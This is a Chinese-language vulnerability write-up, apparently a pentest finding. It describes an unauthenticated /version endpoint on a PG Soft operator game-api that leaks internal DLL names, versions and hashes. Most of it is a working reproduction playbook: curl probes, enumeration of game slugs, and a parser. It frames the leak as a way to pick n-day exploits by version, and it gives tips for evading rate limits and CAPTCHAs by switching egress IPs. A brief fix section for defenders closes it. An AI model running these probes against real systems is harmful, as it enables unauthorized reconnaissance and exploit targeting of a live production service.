# PG Soft game-api /game-api/&lt;game&gt;/version 免鉴权 DLL 清单泄露

## 结论

PG Soft 运营商 game-api（`api.&lt;operator-domain&gt;`）的 `/game-api/&lt;game&gt;/version`
被 APISIX `jwt-auth` 插件**单独豁免**（豁免规则写成精确路径），而该前缀下其它路径全部要 JWT：

- 匿名 `GET /game-api/mahjong-ways/version` → **200 / 4015B**
- 同前缀任意其它路径（`/zzP`、`/version/`、`/version.json`、`/health`、`/config`）
  → **401 / 43B** `{"message":"Missing JWT token in request"}`
- 不存在的 slug → 404 / 36B `{"error_msg":"404 Route Not Found"}`

泄露内容是该游戏服务的内部引擎 DLL 清单：

```json
{
  "PG.Common.GameCore.Engine.dll": {
    "Version": "2.3.0",
    "SHA1": "B3C77A89C7B5102777150C91A2BA81...",
    "MD5": "...",
    "Description": "...",
    "IsCriticalFile": true
  },
  "PG.Common.GameCore.RNG.dll": { "...": "..." },
  "PG.SlotGames.Source.MahjongWays.dll": { "...": "..." }
}
```

另一 slug `diaochan` 返回 3172B / 15 个 DLL，含
`PG.Game.DiaoChan.dll` 10.1.3.0、`PG.SlotGames.Source.DiaoChan.dll` 2.2.3。

价值：
- 引擎/RNG 组件的精确 `Version` → 直接对齐已知漏洞公告的受影响区间，做版本化 nday 选型；
- `SHA1`/`MD5` → 判断哪些游戏共用同一批二进制，界定影响面；
- `IsCriticalFile`/`Description` → 了解内部构建分层与关键组件。

该类问题的本质是**访问控制配置不一致**（精确路由绕过插件），不是服务整体无鉴权。

## 前置条件

- `api.&lt;operator-domain&gt;`:443 可达（可直连边缘 IP + Host 头）；无需任何账号/Cookie/Token。
- 命中特征：同前缀随机路径返回 `401 {"message":"Missing JWT token in request"}`（43B）。
- 必须直连：`curl --noproxy '*'`（Python `requests.Session(); s.trust_env = False`）。
- 建议 `--http1.1 --path-as-is`；限速 ≥1s/请求。

## 复现

### 1) 阴性对照（确认该前缀默认要 JWT）

```bash
curl -sk --noproxy '*' -D - -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' --data '' \
  'https://<API_HOST>/game-api/mahjong-ways/zzP'
```

期望：

```http
HTTP/1.1 401
Content-Length: 43

{"message":"Missing JWT token in request"}
```

### 2) 一发定性（精确路径，不带尾斜杠）

```bash
curl -sk --noproxy '*' -o ver.json -w '%{http_code} %{size_download}\n' \
  'https://<API_HOST>/game-api/mahjong-ways/version'
```

期望：`200 4015`，`ver.json` 顶层键为 `*.dll`，值为
`{"Version":"x.y.z","SHA1":"...","MD5":"...","Description":"...","IsCriticalFile":bool}`。

### 3) 证明豁免只针对精确路径

```bash
for p in version/ version.json health config; do
  printf '%-14s ' "$p"
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
    "https://<API_HOST>/game-api/mahjong-ways/$p"
done
```

全部 `401 43` → 带尾斜杠/加后缀即落回 jwt-auth catch-all，
说明豁免是精确路径规则（既非服务整体无鉴权，也不是路径归一化误判）。

### 4) 按 game slug 横向扩展

```bash
for g in mahjong-ways diaochan; do
  curl -sk --noproxy '*' -o "version_$g.json" -w "$g %{http_code} %{size_download}\n" \
    "https://<API_HOST>/game-api/$g/version"
done
```

- 已部署 slug → 200 + 各自独立 DLL 清单（3~4KB）；
- 未部署 slug（如 `honey-trap/mahjong-ways-2`）→ 404 / 36B `404 Route Not Found`。

### 5) 解析成版本表

```python
#!/usr/bin/env python3
# usage: python3 dlls.py version_mahjong_ways.json
import json, sys
d = json.load(open(sys.argv[1]))
for name, meta in d.items():
    print(f"{name}\t{meta.get('Version')}\t{meta.get('SHA1','')[:12]}\t"
          f"critical={meta.get('IsCriticalFile')}")
```

拿到 `Version` 后与 CVE/公告的受影响版本区间比对，再决定是否深入；
`SHA1` 相同即同批二进制，可直接合并影响面。

## 判据汇总

| 观察 | 结论 |
|---|---|
| 随机路径 401 + `Missing JWT token in request` | catch-all 有 jwt-auth（前置成立） |
| 精确 `/version` 200 + 3~4KB `*.dll` JSON | 免鉴权构建信息泄露成立 |
| 同 slug `version/`、`version.json` → 401 | 豁免只针对精确路径 |
| 多个 game slug 均 200 | 豁免按 slug 泛化，不是单点 |
| 未部署 slug 404 + 36B Route Not Found | 该 slug 无路由，放弃 |
| 200 但正文是 HTML | 命中代理页，漏了 `--noproxy '*'` |

## 失败常见原因

1. **401**：路径带尾斜杠或加了 `.json` 后缀；不要改写路径形态。
2. **401**：用的 slug 不存在但前缀命中了别的 catch-all（先确认 slug 已部署）。
3. **404 + 36B Route Not Found**：该 game slug 未注册路由。
4. **200 但 HTML**：漏 `--noproxy '*'`（本类第一误报源）。
5. **403/连接复位/验证码**：边缘限速，降到 ≥3~5s/请求或换出口 IP。

## 修复建议（给防守方）

APISIX 的 jwt-auth 用正则/前缀覆盖整段 `/game-api/*`，不要为 `/version` 单独建一条
`uri: /game-api/xxx/version` 的豁免路由；健康检查若必须匿名，改成只返回 `{"status":"ok"}`
的独立域名/端口，且不包含任何 DLL 名、哈希与版本。